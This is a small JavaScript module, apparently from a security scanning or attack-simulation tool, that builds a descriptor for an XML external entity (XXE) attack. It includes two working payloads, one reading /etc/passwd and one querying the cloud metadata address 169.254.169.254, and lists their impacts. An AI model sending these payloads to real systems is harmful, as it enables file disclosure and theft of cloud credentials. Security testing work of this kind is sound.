module.exports = function xxeAttack(issue) {
  return {
    type: "XXE",
    source: issue.source || "xml_parser",
    payloads: [
      "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><root>&xxe;</root>",
      "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY xxe SYSTEM \"http://169.254.169.254/latest/meta-data/\">]><root>&xxe;</root>"
    ],
    simulations: [
      "Read local files through an external entity",
      "Probe internal services and metadata endpoints",
      "Trigger parser side effects in unsafe XML handlers"
    ],
    impact: [
      "Sensitive file disclosure",
      "Internal network probing",
      "Cloud metadata theft"
    ],
    attackVector: "INPUT",
    exploitExample: "Send crafted XML to an endpoint that parses XML without disabling external entities.",
    requiresUserInteraction: false,
    success: true,
    severity: issue.severity || "High",
    confidence: issue.confidence || 0.88
  };
};
